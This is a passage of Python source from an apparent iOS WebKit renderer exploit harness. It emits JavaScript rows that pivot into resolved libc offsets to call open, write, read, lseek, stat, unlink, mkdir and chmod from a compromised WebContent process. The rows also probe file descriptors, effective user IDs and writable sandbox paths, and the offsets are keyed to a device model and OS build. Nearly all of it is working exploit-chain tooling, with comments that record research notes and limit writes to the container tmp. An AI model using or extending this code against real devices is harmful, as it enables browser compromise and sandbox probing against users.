                "{if(!fs)fs=BigInt(j+3);fe=BigInt(j+3)}}"
                "window.FY={C:C,h:h,w:fs,r:fe,i:ino,k:K};")
    rows["fy1"] = emit.row_fcall(
        "fy1", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x48"): prims.SlotRef("_open"),
                           emit.Sym("tb+0x50"): prims.SlotRef("_stat64"),
                           emit.Sym("tb+0x58"): prims.SlotRef("_fstat64")}),
        table,
        ops=[("_open", "h+0x200n", "2n"),
             ("_stat64", "h+0x200n", "h+0x480n")]
            + [("_fstat64", "BigInt(%dn)" % j, "h+0x500n+0x88n*BigInt(%dn)" % (j - 3))
               for j in range(3, 9)],
        verdict=["fs.toString(16)", "fe.toString(16)", "gq(ino)",
                 "K.join('/')", "xe"],
        pre="C[64]=f(0x%xn);C[65]=f(0x%xn);" % (h_, t_),
        post=fy1_post, btag=run)
    rows["fy2"] = emit.row_fcall(
        "fy2", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x28"): prims.SlotRef("_write")}),
        table,
        ops=[("_write", "Y.w", "h+0x600n")],
        verdict=["Y.w.toString(16)", "K[0]", "xe"],
        pre="if(!Y||!Y.w)return J({e:'nofd'});C[192]=f(0x7e7e7e7e7e7e7e7en);",
        btag=run)
    # fy4/fy5: the round trip on a file the RENDERER creates (mode 0600, its own
    # uid -- the shape KWR proved writable), because the write to the
    # host-pushed file did not land.  fy4: create+truncate O_RDWR,
    # stat64 -> ino, fstat(3) -> confirm fd 3 is the file, write one burst of
    # 0x7e; fy5: lseek(3, -burst, CUR) back to 0, then one read burst, which
    # runs to EOF and leaves the file's last byte in our buffer.
    h2_, t2_ = emit.qw(b"/tmp/ncfx")
    rows["fy4"] = emit.row_fcall(
        "fy4", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x48"): prims.SlotRef("_open"),
                           emit.Sym("tb+0x50"): prims.SlotRef("_stat64"),
                           emit.Sym("tb+0x58"): prims.SlotRef("_fstat64"),
                           emit.Sym("tb+0x60"): prims.SlotRef("_write")}),
        table,
        ops=[("_open", "h+0x200n", "0x602n"),
             ("_stat64", "h+0x200n", "h+0x480n"),
             ("_fstat64", "3n", "h+0x500n"),
             ("_write", "3n", "h+0x600n")],
        verdict=["gq(ino)", "(R(h+0x508n)===ino)?1:0",
                 "gq(R(h+0x560n))", "K.join('/')", "xe"],
        pre="C[64]=f(0x%xn);C[65]=f(0x%xn);C[192]=f(0x7e7e7e7e7e7e7e7en);"
            % (h2_, t2_),
        post="var ino=R(h+0x488n);window.FY={C:C,h:h,i:ino,w:3n,k:K};",
        btag=run)
    rows["fy5"] = emit.row_fcall(
        "fy5", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x38"): prims.SlotRef("_lseek"),
                           emit.Sym("tb+0x30"): prims.SlotRef("_read")}),
        table,
        ops=[("_lseek", "3n", "0n-BigInt(Y.k[3])"),
             ("_read", "3n", "h+0x400n")],
        verdict=["gq(R(h+0x400n)&0xffn)",
                 "(R(h+0x400n)&0xffn)===0x7en?1:0",
                 "asc(R(h+0x400n)&0xffn)", "K.join('/')", "xe"],
        pre="if(!Y||!Y.C)return J({e:'nox'});C[128]=f(0x2e002e002e002en);",
        btag=run)
    rows["fy3"] = emit.row_fcall(
        "fy3", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x30"): prims.SlotRef("_read")}),
        table,
        ops=[("_read", "Y.r", "h+0x400n")],
        verdict=["Y.r.toString(16)", "K[0]", "gq(R(h+0x400n)&0xffn)",
                 "(R(h+0x400n)&0xffn)===0x7en?1:0",
                 "asc(R(h+0x400n)&0xffn)", "xe"],
        pre="if(!Y||!Y.r)return J({e:'nofr'});C[128]=f(0x2e002e002e002en);",
        btag=run)
    # fd2c: the write->lseek->read round-trip on the fd the previous row of the
    # same document measured (`window.FD`), so one renderer process opens,
    # writes and reads the same descriptor.
    rows["fd2c"] = emit.row_fdio(
        "fd2c", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                            emit.Sym("tb+0x28"): prims.SlotRef("_write"),
                            emit.Sym("tb+0x30"): prims.SlotRef("_read"),
                            emit.Sym("tb+0x38"): prims.SlotRef("_lseek")}),
        table, path=FD_PATH, mode="ior", btag=run, marker=FD_MARK)
    # ---- DD: read-only addressing probe (no plant, no trigger) ------------
    rows["d0"] = emit.row_probe("d0", btag=run)

    return rows, [("CE", ["ce_s"]),
                  ("CF", ["cf_c"]),
                  ("TG1", ["tg1"]),
                  ("TG2", ["tg2"]),
                  ("TG3", ["tg3"]),
                  ("TG4", ["tg4"]),
                  ("TG5", ["tg5"]),
                  ("TG6", ["tg6"]),
                  ("TG7", ["tg7"]),
                  ("TG8", ["tg8"]),
                  ("TG9", ["tg9"]),
                  ("TG10", ["tg10"]),
                  ("TG11", ["tg11"]),
                  ("RC4", ["rc4_ls0", "rc4_op", "rc4_ls1", "euid"]),
                  ("ID", ["id_e2", "id_u", "id_g", "id_eg"]),
                  ("HS", ["hs1", "hs2"]),
                  ("CW", ["cw"]),
                  ("UR", ["ur1", "ur2"]),
                  ("AC", ["ac_cf", "ac_cfd", "acw_hw", "acw_hx", "acw_tw"]),
                  ("FD1", ["fd1"]),
                  ("FD3", ["fd1", "fd1w"]),
                  ("FD4", ["fd1q", "fd2c"]),
                  ("FD5", ["fd1p"]),
                  ("FD6", ["fd1r", "fd2c"]),
                  ("FD7", ["fd7"]),
                  # FD10 = the pivot route as committed.  Its rows carried two
                  # defects (see emit.row_fdex), so the batch now runs the
                  # corrected pair; the committed pair is kept as FD11.
                  ("FD10", ["fx1", "fx2"]),
                  ("FD12", ["fy1", "fy2", "fy3"]),
                  ("FD13", ["fy4", "fy5"]),
                  ("FD11", ["fd9a", "fd2c"]),
                  ("FD8", ["fd1s", "fd2c"]),
                  ("DD", ["d0"]),
                  ("CA", ["ca_e", "ca_m"]),
                  ("CB", ["cb_e", "cb_m"]),
                  ("CC", ["cc_c", "cc_m"]),
                  ("SA1", ["ctl_skip"]),
                  ("SA4", ["probe2", "getcwd0", "euid0"]),
                  ("SA5", ["mkst2", "stat2"]),
                  ("SA6", ["probe3", "euid3", "stat3", "mkst3"]),
                  ("SA7", ["probe5", "cwd5", "euid5"]),
                  ("SA8", ["nl_ok"]),
                  ("SA9", ["nl_poison"]),
                  ("SA10", ["pl2", "pl3"]),
                  ("SA11", ["dif_m"])]


# --- RW: the container-tmp write round trips (nc122, RESEARCH.md §4.4.1 S7) ----
# NOT part of the default page: every row here WRITES, so it is only honest
# once a device roll proved the writable directory (the cw row's beacon) --
# pass that discovered path as `tmp`.  The stat-before/stat-after rule is the
# observer (the rung discards every return): the h-buffer stat destinations
# are sentinel-prefilled, so "ino != 0" means the path existed and "ino == 0"
# means it is gone.  The burst's first call performs the operation; the rest
# fail harmlessly (EEXIST/ENOENT) -- K reports the burst counts.


def _stage_c(path: bytes, base_idx: int) -> str:
    """Stage a NUL-terminated path into the C buffer as f() qwords."""
    b = path + b"\0"
    b += b"A" * (-len(b) % 8)
    out = ""
    for k in range(0, len(b), 8):
        q = int.from_bytes(b[k:k + 8], "little")
        out += "C[%d]=f(0x%xn);" % (base_idx + k // 8, q)
    return out


RW_SENT = "0x314131413141n"   # 48-bit: ~5e13, never a real inode


def _sentinel_c(idxs):
    """Sentinel-prefill the stat-buffer qwords the verdicts actually read.

    A failed stat writes NOTHING, so 'buf == sentinel' reads as 'the path is
    absent'; a successful stat rewrites the whole struct.  That equivalence
    is the before/after observer for every rw row.  `idxs` are C element
    indices (C[k] = h+8k); the sentinel is 64-bit (RW_SENT) so it can never
    collide with a real inode, and the row's verdict compares the SAME
    constant.
    """
    return "".join("C[%d]=f(%s);" % (k, RW_SENT) for k in idxs)


def build_rw(table, tmp: str, run: str = "nc"):
    """-> {tag: js} for the container-tmp write round trips (2.3 S7).

    `tmp` is the WebContent appex's own container tmp, AS DISCOVERED by the
    cw row on the same build (e.g. /private/var/mobile/Containers/Data/
    PluginKitPlugin/<UUID>/tmp).  Nothing here ever touches a system path:
    every path is tmp + '/n122X', created by this document, and unlinked
    again.  The created file's fd is deliberately leaked (naming it would
    cost two more gates; an unlinked-but-open fd dies with the renderer).

    Layout in the chunk buffer: the path lives at h+0x200 (C[64..], 10 qwords
    for a ~73 B path); the two stat buffers at h+0x480 (C[144..]) and
    h+0x520 (C[164..]) -- the struct is 0x90, so 0x480+0x90 = 0x510 and the
    after-buffer must start at/above 0x510: the old 0x500 OVERLAPPED the
    before-struct's tail, so the final absent-stat overwrote the after-
    struct's dev/mode/ino with the first struct's qspare zeros -- wq1's
    exists field read INVERTED (RESEARCH.md).  The burst's first
    call performs the operation; the rest fail harmlessly (EEXIST/ENOENT)
    -- K reports the burst counts.

    `tmp` is validated: it MUST be the PluginKit container tmp (the only
    path the WebContent sandbox allows writes to, RESEARCH.md §4.4.3 Q3), so a
    wrong argument is refused before anything is rendered.

    The stat buffers' verdict-read elements are sentinel-prefilled with
    RW_SENT (~5e13, never a real inode): a failed stat writes NOTHING, so a
    surviving sentinel reads as 'absent'.  wq1 sentinels the after-buffer's
    header+ino pair (its verdict reads h+0x528 through it); wq2/wq3 read
    only h+0x488's sentinel.
    """
    if not tmp.startswith("/private/var/mobile/Containers/Data/PluginKitPlugin/") \
            or not tmp.endswith("/tmp"):
        raise ValueError(
            "build_rw: tmp must be the PluginKit container tmp "
            "(.../PluginKitPlugin/<UUID>/tmp), got %r -- nothing outside it "
            "is writable (RESEARCH.md §4.4.3 Q3)" % tmp)
    nc = emit.page_bound(table)
    rows = {}
    GONE = "(R(h+0x488n)===%s)?1:0" % RW_SENT

    # wq1: stat(absent) -> open(p1, O_CREAT|O_WRONLY|O_TRUNC) -> stat(exists:
    #      ino != sentinel, mode 000) -> unlink(p1) -> stat(absent again).
    #      The created file is mode 000 (x2 pinned to 1) inside the appex's
    #      own tmp, and nothing is left behind.
    pre1 = _stage_c(tmp.encode() + b"/n122a", 64) \
        + _sentinel_c((145, 164, 165))
    rows["wq1"] = emit.row_fcall(
        "wq1", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x28"): prims.SlotRef("_stat64"),
                           emit.Sym("tb+0x30"): prims.SlotRef("_open"),
                           emit.Sym("tb+0x38"): prims.SlotRef("_unlink")}),
        table,
        ops=[("_stat64", "h+0x200n", "h+0x480n"),      # before: absent
             ("_open", "h+0x200n", "0x601n"),          # create (mode 000)
             ("_stat64", "h+0x200n", "h+0x520n"),      # after: exists
             ("_unlink", "h+0x200n", "0n"),            # remove
             ("_stat64", "h+0x200n", "h+0x480n")],     # absent again
        verdict=["'wq1'",
                 "((q=R(h+0x528n))!==0n&&q!==%s)?1:0" % RW_SENT,
                 GONE, "K.join('/')", "xe"],
        pre=pre1, btag=run)

    # wq2: mkdir(p2, 0755) -> stat (a directory) -> rmdir -> stat (gone)
    pre2 = _stage_c(tmp.encode() + b"/n122d", 64) + _sentinel_c((145,))
    rows["wq2"] = emit.row_fcall(
        "wq2", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x28"): prims.SlotRef("_stat64"),
                           emit.Sym("tb+0x30"): prims.SlotRef("_mkdir"),
                           emit.Sym("tb+0x38"): prims.SlotRef("_rmdir")}),
        table,
        ops=[("_mkdir", "h+0x200n", "0x1edn"),         # x1 = 0755 the mode
             ("_stat64", "h+0x200n", "h+0x520n"),      # a directory now
             ("_rmdir", "h+0x200n", "0n"),             # empty dir: removed
             ("_stat64", "h+0x200n", "h+0x480n")],     # absent again
        verdict=["'wq2'", "g16(R(h+0x520n),32)", GONE, "K.join('/')", "xe"],
        pre=pre2, btag=run)

    # wq3: create -> chmod(p3, 0644) -> stat (the mode reads 81a4) -> unlink
    #      -> stat (gone).  chmod/fchmod ride the sandbox's file-write-mode
    #      rule (2.3 S7) -- do not assume EPERM inside the tmp.
    pre3 = _stage_c(tmp.encode() + b"/n122c", 64) + _sentinel_c((145,))
    rows["wq3"] = emit.row_fcall(
        "wq3", prims.Plan({emit.Sym("tb+0x20"): prims.SlotRef("pivot"),
                           emit.Sym("tb+0x28"): prims.SlotRef("_stat64"),
                           emit.Sym("tb+0x30"): prims.SlotRef("_open"),
                           emit.Sym("tb+0x38"): prims.SlotRef("_chmod"),
                           emit.Sym("tb+0x40"): prims.SlotRef("_unlink")}),
        table,
        ops=[("_open", "h+0x200n", "0x601n"),          # create (mode 000)
             ("_chmod", "h+0x200n", "0x1a4n"),         # 0644
             ("_stat64", "h+0x200n", "h+0x520n"),      # mode reads 81a4
             ("_unlink", "h+0x200n", "0n"),            # nothing left behind
             ("_stat64", "h+0x200n", "h+0x480n")],     # absent again
        verdict=["'wq3'", "g16(R(h+0x520n),32)", GONE, "K.join('/')", "xe"],
        pre=pre3, btag=run)
    for tag, js in rows.items():
        if len(js) > 2048:
            raise ValueError(
                "build_rw: %s is %d B (> 2048) -- the tmp argument is too "
                "long to stage (the real PluginKit tmp is 66 B); refuse "
                "rather than ship an over-cap command" % (tag, len(js)))
    return rows


if __name__ == "__main__":
    import offsets
    t = offsets.resolve("iPhone99,11", "24A446")
    rows, batches = build(t, "7f3a11")
    print("harness", len(emit.HARNESS))
    for tag, js in rows.items():
        print("%-10s %d %s" % (tag, len(js), "OK" if len(js) <= 2048 else "TOO LONG"))
    for b, tags in batches:
        print(b, tags)
